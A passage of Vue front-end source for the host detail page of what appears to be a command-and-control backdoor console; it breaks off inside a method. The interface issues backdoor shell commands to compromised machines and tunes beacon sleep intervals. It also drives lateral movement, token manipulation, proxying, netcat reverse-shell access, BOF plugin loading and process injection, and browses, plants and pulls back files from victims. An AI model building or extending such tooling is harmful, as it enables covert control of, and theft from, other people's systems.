<template>
  <div class="page page-fill" v-loading="loading">
    <!-- 头部 -->
    <div class="detail-head">
      <el-button size="small" icon="el-icon-back" @click="$router.push('/host')">返回列表</el-button>
      <div class="dh-main">
        <span class="dot" :class="host.status" />
        <div>
          <div class="dh-title">
            {{ host.hostname }}
            <span class="mono text-3" style="font-size: 13px">PID {{ host.pid }}</span>
            <el-tag size="small" :type="host.online ? 'success' : 'info'">
              {{ host.online ? '在线' : '离线' }}
            </el-tag>
          </div>
          <div class="dh-sub mono">
            {{ host.localIp }} · {{ host.osVersion }} · {{ host.username }} · {{ host.workerName }}
          </div>
        </div>
      </div>
      <div class="toolbar">
        <el-button size="small" icon="el-icon-s-grid" :disabled="!host.id" @click="openProcessBrowser">进程浏览器</el-button>
        <el-button size="small" icon="el-icon-cpu" :disabled="!host.id" @click="openPluginRuntime">运行中插件</el-button>
        <el-button size="small" icon="el-icon-share" :disabled="!host.id" @click="openLateral">横向链路</el-button>
        <el-button v-if="canTokenOps" size="small" icon="el-icon-key" :disabled="!host.id" @click="openToken">令牌操作</el-button>
        <el-button v-if="canProxyDanger" size="small" icon="el-icon-position" :disabled="!host.id" @click="goProxy">建立代理</el-button>
        <el-button size="small" icon="el-icon-connection" :disabled="!host.id" @click="openNcReverse">NC 反弹接入</el-button>
        <el-button size="small" icon="el-icon-switch-button" :disabled="!host.online" @click="offline">下线主机</el-button>
        <el-button size="small" type="danger" plain icon="el-icon-delete" @click="remove">删除</el-button>
      </div>
    </div>

    <!-- 内网主机入口横幅：直连主机不出现 -->
    <div v-if="isLateral" class="lateral-banner">
      <div class="lb-mark">内网</div>
      <div class="lb-main">
        <div class="lb-title">
          经父级横向链路接入
          <span class="lb-parent">{{ parentLabel }}</span>
        </div>
        <div class="lb-sub mono">
          <span>{{ routeText }}</span>
          <span class="lb-sep">·</span>
          <span>链路 {{ lateralStateText }}</span>
          <span class="lb-sep">·</span>
          <span>深度 L{{ host.depth || 0 }}</span>
          <span v-if="host.entryAddr" class="lb-sep">·</span>
          <span v-if="host.entryAddr">入口 {{ host.entryAddr }}</span>
        </div>
      </div>
      <el-button link size="small" class="lb-link" @click="goParent">查看父级</el-button>
    </div>

    <div class="grid grid-12 detail-grid">
      <!-- 主区域 -->
      <div class="span-8 detail-main">
        <el-tabs v-model="tab" type="border-card" class="tabs fill-tabs" :before-leave="beforeLeaveTab">
          <!-- 基本信息 -->
          <el-tab-pane name="info">
            <template #label><span><el-icon><InfoFilled /></el-icon> 基本信息</span></template>

            <dl class="dl info-dl">
              <dt>主机名</dt>
              <dd class="mono">{{ host.hostname }}</dd>
              <dt>主机本地 IP</dt>
              <dd class="mono">{{ host.localIp }}</dd>
              <dt>出口 IP</dt>
              <dd class="mono">{{ host.exitIp }}</dd>
              <dt>运行账户</dt>
              <dd class="mono">{{ host.username }}</dd>
              <dt>操作系统</dt>
              <dd>{{ host.osVersion }} <span class="text-3 mono">{{ host.osType }}</span></dd>
              <dt>PID</dt>
              <dd class="mono">{{ host.pid }}</dd>
              <dt>编译语言</dt>
              <dd>{{ host.codeType }}</dd>
              <dt>最后心跳</dt>
              <dd class="mono">
                {{ host.onlineAt }}
                <span class="text-3">（{{ relativeTime(host.onlineAt) }}）</span>
              </dd>
              <dt>睡眠倒计时</dt>
              <dd>
                <count-down :seconds="host.sleepSeconds" :running="host.online" />
                <span class="text-3">· 休眠间隔 {{ host.sleepSeconds }}s</span>
                <span class="sleep-edit">
                  <el-input-number v-model="sleepInput" :min="1" :max="86400" size="small" controls-position="right" />
                  <el-button size="small" type="primary" plain @click="saveSleep">应用</el-button>
                </span>
              </dd>
              <dt>所属监听器</dt>
              <dd>
                <span class="mono">{{ host.workerName }}</span>
                <el-tag size="small" type="success" style="margin-left: 6px">监听器节点</el-tag>
              </dd>
              <dt>接入方式</dt>
              <dd>
                <span class="entry-tag" :class="isLateral ? 'lateral' : 'direct'">{{ isLateral ? `内网 L${host.depth || 0}` : '直连' }}</span>
                <span class="text-3" style="margin-left: 8px">{{ isLateral ? routeText : '直接回连监听器节点' }}</span>
              </dd>
              <template v-if="isLateral">
                <dt>父级主机</dt>
                <dd>
                  <el-button link size="small" @click="goParent">{{ parentLabel }}</el-button>
                  <span class="text-3" style="margin-left: 8px">链路 {{ lateralStateText }}</span>
                </dd>
              </template>
            </dl>

            <div class="remark-box">
              <div class="rb-head">
                <span class="ds-title" style="margin: 0">备注</span>
                <span class="text-3" style="font-size: 12px">用于标记主机角色、处置进度</span>
              </div>
              <el-input v-model="remark" type="textarea" :rows="3" maxlength="200" show-word-limit placeholder="填写该主机的处置说明…" />
              <div class="rb-foot">
                <el-button size="small" type="primary" icon="el-icon-check" @click="saveRemark">保存备注</el-button>
              </div>
            </div>
          </el-tab-pane>

          <!-- 指令执行 -->
          <el-tab-pane name="cmd">
            <template #label><span><el-icon><Operation /></el-icon> 指令执行</span></template>

            <div class="quick-cmds">
              <span class="qc-label">快捷指令</span>
              <el-tag v-for="c in quickCommands" :key="c" size="small" class="qc-item" @click="cmd = c">{{ c }}</el-tag>
            </div>

            <div class="cmd-bar">
              <el-input
                v-model="cmd"
                type="textarea"
                :rows="3"
                placeholder="输入后门指令，例如：shell whoami / execute C:\Windows\System32\calc.exe / help（Ctrl+Enter 执行）"
                class="cmd-input"
                @keydown.ctrl.enter="run()"
              />
              <div class="cmd-actions">
                <el-button size="small" type="primary" icon="el-icon-video-play" :loading="sending" @click="run()">执行指令</el-button>
                <el-button size="small" :loading="sending" @click="run('help')">可用指令</el-button>
                <el-button v-if="canDanger" size="small" icon="el-icon-delete" @click="clearLog">清空日志</el-button>
                <span class="text-3" style="font-size: 11.5px; margin-left: auto">
                  任务异步下发，停留在本页签时每 4 秒拉取一次执行日志
                </span>
              </div>
            </div>

            <div v-if="cmdOutput" class="cmd-output">
              <div class="co-head">
                <span class="ds-title" style="margin: 0">指令输出</span>
                <el-button link size="small" @click="cmdOutput = ''">关闭</el-button>
              </div>
              <pre class="co-body">{{ cmdOutput }}</pre>
            </div>

            <div class="log-head">
              <span class="ds-title" style="margin: 0">主机执行日志</span>
              <el-radio-group v-model="logFilter" size="small" style="margin-left: 12px">
                <el-radio-button value="all">全部</el-radio-button>
                <el-radio-button value="cmd">命令</el-radio-button>
                <el-radio-button value="file">文件</el-radio-button>
                <el-radio-button value="other">其他</el-radio-button>
              </el-radio-group>
              <span class="text-3 mono" style="font-size: 11.5px; margin-left: auto">
                {{ taskLogs.length }} 条 · 命令 {{ cmdLogs.length }} 条<template v-if="taskLogs.length > 200"> · 仅渲染最近 200 条</template>
              </span>
            </div>
            <el-alert
              v-if="logError"
              :title="logError"
              type="warning"
              :closable="false"
              show-icon
              style="margin-bottom: 8px"
            />
            <div class="terminal log-box" :class="{ 'is-empty': !lines.length }" ref="logBox">
              <div v-for="(l, i) in lines" :key="i" class="l">
                <span class="ts">{{ l.ts }}</span>
                <span v-if="l.user" class="user">{{ l.user }}</span>
                <span v-if="l.shot" class="shot-line">
                  <el-image :src="l.shot" fit="contain" :preview-src-list="[l.shot]" hide-on-click-modal class="log-shot" />
                  <span class="text-3 mono shot-note">截图 {{ l.shotLen }} 字节{{ l.shotTruncated ? '（已截断）' : '' }} · 点击放大</span>
                </span>
                <span v-else :class="['txt', l.type]">{{ l.text }}</span>
                <span v-if="l.meta" class="meta">{{ l.meta }}</span>
              </div>
              <div v-if="!lines.length" class="text-3" style="padding: 8px 0">
                暂无执行日志，在上方输入命令或使用文件管理触发操作。
              </div>
            </div>
          </el-tab-pane>

          <!-- 文件管理 -->
          <el-tab-pane name="file">
            <template #label><span><el-icon><FolderOpened /></el-icon> 文件管理</span></template>

            <div class="file-bar">
              <span class="lb-label">文件管理节点</span>
              <node-select v-model="fileWorkerId" kind="file" placeholder="选择文件管理节点" style="width: 220px" @change="onFileNodeChange" />
              <el-input v-model="pathInput" size="small" class="path-input mono" placeholder="主机目录，如 /tmp 或 C:\Users" @keyup.enter="goPath(pathInput)" />
              <el-button size="small" icon="el-icon-refresh" :disabled="dirWaiting" @click="loadDir(true)">刷新</el-button>
              <el-button size="small" icon="el-icon-top" @click="goUp">上级</el-button>
              <el-button size="small" icon="el-icon-folder-add" @click="createDir">新建目录</el-button>
              <el-button size="small" type="primary" icon="el-icon-upload2" :disabled="!fileWorkerId" @click="openFilePick">
                上传到主机
              </el-button>
            </div>

            <div class="path-line">
              <el-icon class="text-warn"><FolderOpened /></el-icon>
              <span class="mono">{{ currentPath || '-' }}</span>
              <span class="text-3" style="font-size: 11.5px">（目录列举经 0xA4 异步回报，文件经所选文件管理节点中转）</span>
            </div>

            <!-- 等待目录回显：旋转指示 + 已等待/上限，等待上限按后门休眠间隔计算 -->
            <div v-if="dirWaiting" class="dir-wait" role="status" aria-live="polite">
              <span class="dw-spinner" aria-hidden="true" />
              <span class="dw-text">正在等待目标主机回报目录…</span>
              <span class="dw-meta mono">休眠间隔 {{ dirWaitSleep }}s · 已等待 {{ dirWaitedSec }}s / 最长 {{ dirWaitBudgetSec }}s</span>
              <span class="dw-hint text-3">{{ host.online ? '可继续使用其他功能；离开本页自动停止' : '主机离线，任务会在其上线后执行' }}</span>
              <el-button class="dw-cancel" size="small" plain @click="cancelDirWait">取消等待</el-button>
            </div>
            <!-- 列表内容仍属于上一个目录（超时 / 取消 / 请求失败）：行操作必须禁用，
                 否则在旧列表上点「进入」会拼出 C:\a\a 这类重复路径 -->
            <div v-if="dirStale" class="dir-stale" role="alert">
              <el-icon class="text-warn"><WarningFilled /></el-icon>
              <div class="ds-main">
                <span class="ds-text">{{ dirError || `「${currentPath}」的目录内容尚未回显` }}</span>
                <span class="ds-sub text-3">下方列表是「{{ listingPath }}」上一次回显的内容，操作已禁用</span>
              </div>
              <el-button size="small" type="primary" link @click="retryDir">重试</el-button>
              <el-button size="small" link @click="backToListed">返回「{{ listingPath }}」</el-button>
            </div>
            <el-alert
              v-if="dirError && !dirStale"
              class="dir-error"
              :title="dirError"
              type="warning"
              :closable="true"
              show-icon
              @close="dirError = ''"
            />

            <!-- 目录工具条：总数 + 过滤。大目录先过滤再分页，避免一次渲染上千行 -->
            <div class="dir-tools">
              <span class="dt-count text-3">
                共 {{ dirCounts.total }} 项 · {{ dirCounts.dirs }} 个文件夹 / {{ dirCounts.files }} 个文件<template
                  v-if="dirFiltered"
                > · 命中 {{ filteredEntries.length }} 项</template>
              </span>
              <div class="dt-spacer" />
              <el-checkbox v-model="showFoldersOnly" size="small">仅看文件夹</el-checkbox>
              <el-input
                v-model="dirKeyword"
                size="small"
                class="dir-filter"
                placeholder="按名称过滤"
                prefix-icon="el-icon-search"
                clearable
              />
            </div>

            <div class="fill-table file-table">
              <el-table :key="tableKey" v-loading="fileLoading" :data="pagedEntries" size="small" height="100%" empty-text=" " style="width: 100%">
                <el-table-column label="名称" :min-width="isMobile ? 150 : 240">
                  <template #default="{ row }">
                    <div class="f-name">
                      <el-icon :class="row.dir ? 'text-warn' : 'text-info'">
                        <component :is="row.dir ? 'Folder' : 'Document'" />
                      </el-icon>
                      <span class="mono ellipsis">{{ row.name }}</span>
                    </div>
                  </template>
                </el-table-column>
                <el-table-column v-if="!isMobile" label="大小" width="108">
                  <template #default="{ row }"><span class="mono text-3">{{ row.dir ? '-' : row.sizeText }}</span></template>
                </el-table-column>
                <el-table-column v-if="!isMobile" label="权限" width="126">
                  <template #default="{ row }"><span class="mono text-3">{{ row.perm || '-' }}</span></template>
                </el-table-column>
                <el-table-column label="操作" :width="isMobile ? 120 : 150" :fixed="isMobile ? false : 'right'">
                  <template #default="{ row }">
                    <el-button v-if="row.dir" link size="small" :disabled="dirBusy" @click="enterDir(row)">进入</el-button>
                    <el-button v-else link size="small" :disabled="dirBusy" @click="downloadHostFile(row)">回传</el-button>
                    <el-button link size="small" class="text-danger" :disabled="dirBusy" @click="removeHostFile(row)">删除</el-button>
                  </template>
                </el-table-column>
                <template #empty>
                  <div class="table-empty">
                    <el-icon><FolderOpened /></el-icon>
                    <span>{{ dirEmptyText }}</span>
                  </div>
                </template>
              </el-table>
            </div>
            <div v-if="filteredEntries.length > dirPageSize" class="dir-pager">
              <el-pagination
                background
                size="small"
                layout="total, sizes, prev, pager, next"
                :total="filteredEntries.length"
                :page-sizes="[100, 200, 500, 1000]"
                v-model:current-page="dirPage"
                v-model:page-size="dirPageSize"
              />
            </div>

            <div class="log-head sync-head">
              <span class="ds-title" style="margin: 0">回传文件（sync 分区）</span>
              <span class="text-3" style="font-size: 11.5px">共 {{ syncFiles.length }} 项</span>
              <el-button size="small" icon="el-icon-refresh" @click="loadSync" :disabled="!fileWorkerId">刷新</el-button>
            </div>
            <div class="fill-table file-table sync-table">
              <el-table :key="tableKey" v-loading="syncLoading" :data="pagedSync" size="small" height="100%" style="width: 100%">
                <el-table-column label="文件名" :min-width="isMobile ? 170 : 220">
                  <template #default="{ row }"><span class="mono ellipsis">{{ row.name }}</span></template>
                </el-table-column>
                <el-table-column v-if="!isMobile" label="大小" width="100">
                  <template #default="{ row }"><span class="mono text-3">{{ row.sizeText }}</span></template>
                </el-table-column>
                <el-table-column v-if="!isMobile" label="回传时间" width="166">
                  <template #default="{ row }"><span class="mono text-3">{{ row.timeText }}</span></template>
                </el-table-column>
                <el-table-column label="操作" width="90">
                  <template #default="{ row }">
                    <el-button link size="small" @click="downloadSync(row)">下载</el-button>
                  </template>
                </el-table-column>
                <template #empty>
                  <div class="table-empty">
                    <el-icon><FolderOpened /></el-icon>
                    <span>{{ syncLoading ? '正在加载回传文件…' : '暂无回传文件' }}</span>
                  </div>
                </template>
              </el-table>
            </div>
            <div v-if="syncFiles.length > syncPageSize" class="dir-pager sync-pager">
              <el-pagination
                background
                size="small"
                layout="total, prev, pager, next"
                :total="syncFiles.length"
                v-model:current-page="syncPage"
                v-model:page-size="syncPageSize"
              />
            </div>
          </el-tab-pane>

          <!-- 超级终端 / 加载插件：点击打开弹窗，不切换内容（由 before-leave 拦截） -->
          <el-tab-pane name="terminal" :disabled="!host.online">
            <template #label><span :title="host.online ? '' : '主机离线'"><el-icon><Monitor /></el-icon> 超级终端</span></template>
          </el-tab-pane>
          <el-tab-pane name="bof">
            <template #label><span :title="loadPluginHint"><el-icon><FolderOpened /></el-icon> 加载插件</span></template>
          </el-tab-pane>
        </el-tabs>
      </div>

      <!-- 侧栏 -->
      <div class="span-4 detail-side">
        <div class="panel side-panel">
          <div class="panel-head">
            <div class="panel-title"><span class="dot" />会话概况</div>
          </div>
          <div class="panel-body">
            <div class="spec-grid">
              <div class="spec"><span class="s-num mono">{{ cmdLogs.length }}</span><span class="s-label">指令数</span></div>
              <div class="spec"><span class="s-num mono">{{ host.sleepSeconds }}s</span><span class="s-label">休眠间隔</span></div>
              <div class="spec"><span class="s-num mono">{{ onlineMinutes }}</span><span class="s-label">在线分钟</span></div>
              <div class="spec"><span class="s-num mono">{{ host.osType || '-' }}</span><span class="s-label">系统</span></div>
            </div>
          </div>
        </div>

        <div class="panel side-panel side-topo">
          <div class="panel-head">
            <div class="panel-title"><span class="dot" />链路拓扑</div>
          </div>
          <div class="panel-body">
            <div class="topo">
              <div class="tnode">
                <el-icon><Cpu /></el-icon>
                <div class="tn-body">
                  <div class="tn-name">master</div>
                  <div class="tn-sub mono">按需 RPC 调度</div>
                </div>
              </div>
              <div class="tline"><span class="tl-label mono">按需拨号</span></div>
              <div class="tnode">
                <el-icon><Headset /></el-icon>
                <div class="tn-body">
                  <div class="tn-name">{{ host.workerName || '-' }}</div>
                  <div class="tn-sub mono">{{ listenerAddr }} · 监听器节点</div>
                </div>
              </div>
              <template v-if="isLateral">
                <div class="tline"><span class="tl-label mono">横向链路 {{ routeText }}</span></div>
                <div class="tnode">
                  <el-icon><Connection /></el-icon>
                  <div class="tn-body">
                    <div class="tn-name">{{ parentLabel }}</div>
                    <div class="tn-sub mono">父级主机 · 链路 {{ lateralStateText }}</div>
                  </div>
                </div>
                <div class="tline"><span class="tl-label mono">链路中继 / 控制面</span></div>
              </template>
              <div v-else class="tline"><span class="tl-label mono">HTTP 心跳 / 任务</span></div>
              <div class="tnode active">
                <el-icon><Monitor /></el-icon>
                <div class="tn-body">
                  <div class="tn-name">{{ isLateral ? hostAddrLabel(host) : host.localIp }}</div>
                  <div class="tn-sub mono">{{ isLateral ? `内网 L${host.depth || 0} · 入口地址` : `出口 ${host.exitIp}` }}</div>
                </div>
              </div>
            </div>
          </div>
        </div>

        <div class="panel side-panel">
          <div class="panel-head">
            <div class="panel-title"><span class="dot" />快速跳转</div>
          </div>
          <div class="panel-body">
            <div class="quick-links">
              <div class="ql" @click="tab = 'cmd'"><el-icon><Operation /></el-icon>指令执行</div>
              <div class="ql" @click="switchFileTab"><el-icon><FolderOpened /></el-icon>文件管理</div>
              <div class="ql" @click="tab = 'info'"><el-icon><InfoFilled /></el-icon>基本信息</div>
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- 超级终端：选一个终端节点，浏览器直连该节点，被控端经 0xB3 接入 -->
    <terminal-dialog :value="terminalVisible" :host="host" @input="terminalVisible = $event" />

    <!-- 加载插件：Windows x64 主机可加载 BOF，按 manifest 渲染参数表单 -->
    <bof-load-dialog ref="bofDialog" :host="host" :file-worker-id="fileWorkerId" @success="onBofSuccess" />

    <!-- 进程浏览器：0xA2 v2 快照，行内注入（0xB4）与终止（0xAA） -->
    <process-browser-dialog ref="procDialog" :host="host" @success="onProcessAction" />

    <!-- 运行中插件：0xAB list/kill，插件不限时运行，长跑插件在这里观测与终止 -->
    <plugin-runtime-dialog ref="pluginRuntimeDialog" :host="host" />

    <!-- NC 反弹接入：铸发一次性凭据并生成带凭据首行的反弹命令 -->
    <nc-reverse-dialog ref="ncReverseDialog" :host-id="host.id" />
    <lateral-dialog ref="lateralDialog" :host="host" />
    <token-dialog ref="tokenDialog" :host="host" @action="onProcessAction" />

    <!-- 上传到主机：从所选文件管理节点的存储分区挑一个文件 -->
    <file-pick-dialog
      ref="filePick"
      :file-worker-id="fileWorkerId"
      title="选择要投递到主机的文件"
      @confirm="onPickFile"
    />
  </div>
</template>

<script>
import NodeSelect from '@/components/NodeSelect.vue'
import CountDown from '@/components/CountDown.vue'
import TerminalDialog from '@/components/TerminalDialog.vue'
import FilePickDialog from '@/components/FilePickDialog.vue'
import BofLoadDialog from '@/components/BofLoadDialog.vue'
import ProcessBrowserDialog from '@/components/ProcessBrowserDialog.vue'
import PluginRuntimeDialog from '@/components/PluginRuntimeDialog.vue'
import NcReverseDialog from '@/components/NcReverseDialog.vue'
import LateralDialog from '@/components/LateralDialog.vue'
import TokenDialog from '@/components/TokenDialog.vue'
import responsive from '@/mixins/responsive'
import { getHost, exitHost, removeHost, setRemark, setSleep, getTaskLog, clearTaskLog, runCommand, getHostDir, parseHostDir, deleteHostFile, createHostDir, uploadToHost, downloadFromHost } from '@/api/hosts'
import { listSync, download as downloadObject } from '@/api/files'
import { hostAddrLabel, hostParentLabel, lateralStateLabel, lateralTechniqueLabel } from '@/api/normalize'
import { relativeTime } from '@/utils/format'
import { dirWaitBudgetMs, dirPollIntervalMs } from '@/utils/fileWait'
import { renderPluginResult } from '@/utils/screenshotBlock'
import { quickHostCommands } from '@/utils/hostCommandHints'

// 文件类任务：列目录、投递、回传、删除、压缩、重命名、新建目录。
const FILE_TASK_TYPES = ['0xA4', '0xA5', '0xA6', '0xA7', '0xA9', '0xB0', '0xB1']
// 命令类任务：0xA1（shell）与 0xB2（execute）都按完整多行回显渲染。
const COMMAND_TASK_TYPES = ['0xA1', '0xB2']

export default {
  name: 'HostDetail',
  components: { NodeSelect, CountDown, TerminalDialog, FilePickDialog, BofLoadDialog, ProcessBrowserDialog, PluginRuntimeDialog, NcReverseDialog, LateralDialog, TokenDialog },
  mixins: [responsive],
  data() {
    return {
      loading: false,
      tab: 'info',
      host: {},
      remark: '',
      sleepInput: 60,
      cmd: '',
      cmdOutput: '',
      sending: false,
      allLogs: [],
      logFilter: 'all',
      logLoading: false,
      logError: '',
      logTimer: null,
      fileWorkerId: '',
      fileLoading: false,
      fileLoaded: false,
      currentPath: '',
      pathInput: '',
      // 当前 dirs/files 实际属于哪个目录：等待/取消/超时后据此判断表格内容是否仍是旧目录
      listingPath: '',
      // 目录请求序号：导航过快时旧请求/旧轮询不得覆盖或取消新请求
      dirSeq: 0,
      dirs: [],
      files: [],
      dirTimer: null,
      // 目录回显等待：等待上限按后门休眠间隔计算（见 utils/fileWait.js）
      dirWaiting: false,
      dirError: '',
      dirWaitPath: '',
      dirWaitBaseline: null,
      dirWaitStartedAt: 0,
      dirWaitBudgetMs: 0,
      dirWaitSleep: 0,
      dirWaitBudgetSec: 0,
      dirWaitedSec: 0,
      // 页面隐藏时暂停轮询：把暂停时长从等待计时里扣掉，避免后台标签页耗尽等待预算
      dirPausedAt: 0,
      dirTickTimer: null,
      // 目录/回传列表的过滤与分页：大目录只渲染当前页，避免一次铺上千行
      dirKeyword: '',
      showFoldersOnly: false,
      dirPage: 1,
      dirPageSize: 100,
      syncPage: 1,
      syncPageSize: 50,
      // 回传文件列表的请求序号：切文件节点时旧响应不得覆盖新列表
      syncSeq: 0,
      nowSec: Math.floor(Date.now() / 1000),
      uploadLoading: false,
      syncFiles: [],
      syncLoading: false,
      terminalVisible: false
    }
  },
  computed: {
    // 危险操作档（终止进程、注入、清空日志、移除主机）
    canDanger() {
      return this.$store.getters.hasPerm('host:danger')
    },
    // 代理管理危险档：创建转发需要 proxy:danger
    canProxyDanger() {
      return this.$store.getters.hasPerm('proxy:danger')
    },
    isWindows() {
      return String(this.host.osType || '').toLowerCase().indexOf('win') >= 0
    },
    isLinux() {
      return String(this.host.osType || '').toLowerCase().indexOf('linux') >= 0
    },
    // 内网主机：节点侧 lateral 元数据存在即判定，不依赖链路明细是否读取成功。
    isLateral() {
      return this.host.entry === 'lateral' || !!(this.host.lateral && this.host.lateral.link_id)
    },
    parentLabel() {
      return hostParentLabel(this.host)
    },
    routeText() {
      const link = this.host.lateralLink || this.host.lateral || {}
      const transport = String(link.transport || '').toUpperCase()
      const direction = link.direction || ''
      const tech = lateralTechniqueLabel(link.technique)
      return [transport, direction, tech].filter(Boolean).join(' · ') || '链路明细未知'
    },
    lateralStateText() {
      const link = this.host.lateralLink || this.host.lateral || {}
      return lateralStateLabel(link.state)
    },
    canLoadBof() {
      return !!this.host.online && this.isWindows && String(this.host.cpu || '').toLowerCase() === 'amd64'
    },
    canLoadPlugin() {
      return !!this.host.online && (this.canLoadBof || this.isLinux)
    },
    canTokenOps() {
      const caps = String(this.host.caps || '').split(',').map((s) => s.trim())
      return !!this.host.online &&
        String(this.host.osType || '').toLowerCase().indexOf('win') >= 0 &&
        caps.indexOf('token_ops_v1') >= 0
    },
    loadPluginHint() {
      return this.canLoadPlugin ? '' : '仅支持在线 Windows x64 或 Linux 主机加载插件'
    },
    quickCommands() {
      return quickHostCommands(this.isWindows, this.isLinux)
    },
    cmdLogs() {
      return this.allLogs.filter((l) => COMMAND_TASK_TYPES.indexOf(l.type) >= 0)
    },
    taskLogs() {
      const all = this.allLogs || []
      switch (this.logFilter) {
        case 'cmd':
          return all.filter((l) => COMMAND_TASK_TYPES.indexOf(l.type) >= 0)
        case 'file':
          return all.filter((l) => FILE_TASK_TYPES.indexOf(l.type) >= 0)
        case 'other':
          return all.filter((l) => COMMAND_TASK_TYPES.indexOf(l.type) < 0 && FILE_TASK_TYPES.indexOf(l.type) < 0)
        default:
          return all
      }
    },
    lines() {
      const out = []
      // 任务日志接口一次返回该主机的全部记录（按时间倒序），
      // 只渲染最近 200 条，避免长期运行后日志面板把页面卡死。
      this.taskLogs
        .slice(0, 200)
        .sort((a, b) => a.time - b.time)
        .forEach((l) => {
          // 精确到秒：MM-DD HH:MM:SS（完整时间见右侧 meta）。
          const ts = (l.timeText || '').slice(5)
          const action = l.action || '任务'
          const summary = l.summary || l.content || ''
          const isCmd = COMMAND_TASK_TYPES.indexOf(l.type) >= 0
          const isPluginTask = l.type === '0xA8'
          out.push({
            ts,
            user: l.username || '-',
            type: isCmd ? 'cmd' : 'act',
            text: isCmd ? action + '：' + summary : action + '：' + (summary || '-')
          })
          if (isCmd || isPluginTask) {
            if (l.status === 'done') {
              const text = String(l.result || '')
              if (isPluginTask) {
                // 截图标记块在整段结果上解析：图片不受 256 KiB 文本上限
                // 影响，文本段共享同一预算并照旧按行拆分。
                const rendered = renderPluginResult(text, 256 * 1024)
                rendered.rows.forEach((r) =>
                  out.push({ ts: '', type: 'out', text: r.text || '', shot: r.shot, shotLen: r.shotLen, shotTruncated: r.shotTruncated })
                )
                if (rendered.truncated) {
                  out.push({ ts: '', type: 'out', text: '（输出超长，已截断）' })
                }
              } else {
                text.split(/\r?\n/).forEach((r) => out.push({ ts: '', type: 'out', text: r }))
              }
              out.push({ ts: '', type: 'ok', text: '回显已更新', meta: l.timeText })
            } else {
              out.push({ ts: '', type: 'pending', text: '等待目标主机回报…', meta: l.timeText })
            }
            return
          }
          if (l.status === 'done') {
            const rows = (l.result || '')
              .split(/\r?\n/)
              .filter((r) => r !== '')
              .slice(0, 4)
            rows.forEach((r) =>
              out.push({ ts: '', type: 'out', text: r.length > 300 ? r.slice(0, 300) + '…' : r })
            )
            out.push({ ts: '', type: 'ok', text: '已完成', meta: l.timeText })
          } else {
            out.push({ ts: '', type: 'pending', text: '等待目标主机回报…', meta: l.timeText })
          }
        })
      return out
    },
    entries() {
      return this.dirs.concat(this.files)
    },
    /**
     * 表格里的内容是否还属于「上一个目录」。
     *
     * 目录列举是异步任务，等待超时、取消等待或请求失败后 currentPath 已经指向
     * 新目录，而 dirs/files 仍是旧目录的结果。此时若允许点「进入」，拼出来的是
     * `C:\a\a` 这类重复路径（旧列表里的 a 被又一次拼到新路径后面），
     * 所以必须靠这个标志禁用行操作。
     *
     * 请求在途与等待回显期间 fileLoading 均为 true（等待结果靠它维持表格遮罩），
     * 因此这里只在「已经彻底停下」时才判定为过期，避免导航时闪一下提示条。
     */
    dirStale() {
      return !this.fileLoading && !!this.listingPath && this.currentPath !== this.listingPath
    },
    /** 目录行操作是否应当禁用：请求在途、等待回显中，或列表仍是旧目录的内容。 */
    dirBusy() {
      return this.fileLoading || this.dirStale
    },
    /**
     * 空表提示：等待 / 取消 / 超时后不能用「该目录暂无内容」，
     * 否则会被读成「目录是空的」，掩盖内容其实还没回显。
     */
    dirEmptyText() {
      if (this.dirWaiting) return '正在等待目标主机回报目录…'
      if (this.dirStale || this.dirError) return '目录内容尚未回显'
      if (this.dirFiltered) return '没有匹配的条目'
      return '该目录暂无内容'
    },
    // 断点变化时列会增删，重建表格避免表头与单元格错位（与主机列表同一套口径）
    tableKey() {
      return `${this.isMobile ? 'm' : 'd'}${this.isTablet ? 't' : 'd'}`
    },
    dirCounts() {
      return { total: this.entries.length, dirs: this.dirs.length, files: this.files.length }
    },
    /** 是否处于过滤状态（用于计数文案与空表提示）。 */
    dirFiltered() {
      return !!(this.dirKeyword || this.showFoldersOnly)
    },
    /**
     * 目录过滤：文件夹优先的顺序保持不变，只按名称与类型筛选。
     * 大目录（几万条）先过滤再分页，表格只渲染当前页。
     */
    filteredEntries() {
      if (!this.dirFiltered) return this.entries
      const k = String(this.dirKeyword || '').trim().toLowerCase()
      return this.entries.filter((e) => {
        if (this.showFoldersOnly && !e.dir) return false
        if (k && !String(e.name || '').toLowerCase().includes(k)) return false
        return true
      })
    },
    pagedEntries() {
      const start = (this.dirPage - 1) * this.dirPageSize
      return this.filteredEntries.slice(start, start + this.dirPageSize)
    },
    pagedSync() {
      const start = (this.syncPage - 1) * this.syncPageSize
      return this.syncFiles.slice(start, start + this.syncPageSize)
    },
    onlineMinutes() {
      if (!this.host.aliveTime) return 0
      // nowSec 由日志轮询刷新，避免这里读 Date.now() 却没有响应式依赖而长期不更新
      return Math.max(0, Math.round((this.nowSec - this.host.aliveTime) / 60))
    },
    listenerAddr() {
      const w = this.$store.getters.workerByName(this.host.workerName)
      return w ? w.addr : '-'
    }
  },
  watch: {
    tab(val) {
      if (val === 'file' && !this.fileLoaded) {
        this.fileLoaded = true
        this.loadDir(false)
        this.loadSync()
      }
      if (val === 'cmd') {
        // 日志轮询只在指令页签跑：切过来立刻补一次，不做无谓的后台拉取
        this.refreshLogs()
        this.$nextTick(() => this.scrollLogToBottom())
      }
    },
    // 过滤条件或每页条数变化后回到第一页，避免停在越界的空页
    dirKeyword() {
      this.dirPage = 1
    },
    showFoldersOnly() {
      this.dirPage = 1
    },
    dirPageSize() {
      this.dirPage = 1
    },
    syncPageSize() {
      this.syncPage = 1
    },
    // 新日志到达时，只有用户本来就在底部才自动跟随，避免打断向上翻阅
    lines() {
      this.autoScrollLog()
    }
  },
  async created() {
    try {
      await this.loadHost()
    } catch (e) {
      // 接口错误已由请求拦截器提示；这里只补“主机不存在”的提示，
      // 并返回列表，避免留在空白详情页。
      if (e && e.message === '主机不存在') {
        this.$message.error('主机不存在或已被移除')
      }
      this.$router.replace('/host')
      return
    }
    await this.$store.dispatch('ensureWorkers').catch(() => {})
    const fileNodes = this.$store.getters.fileNodes
    if (fileNodes.length) {
      this.fileWorkerId = (fileNodes.find((w) => w.online) || fileNodes[0]).id
    }
    this.logTimer = setInterval(this.tickLogs, 4000)
  },
  mounted() {
    if (typeof document !== 'undefined') document.addEventListener('visibilitychange', this.onPageVisibility)
  },
  beforeUnmount() {
    clearInterval(this.logTimer)
    if (typeof document !== 'undefined') document.removeEventListener('visibilitychange', this.onPageVisibility)
    // 离开页面时静默停止等待：不弹超时提示，任务结果仍会进入主机执行日志
    this.dirSeq++
    this.finishDirWait()
  },
  methods: {
    hostAddrLabel,
    async loadHost() {
      this.loading = true
      try {
        const worker = this.$route.query.worker || ''
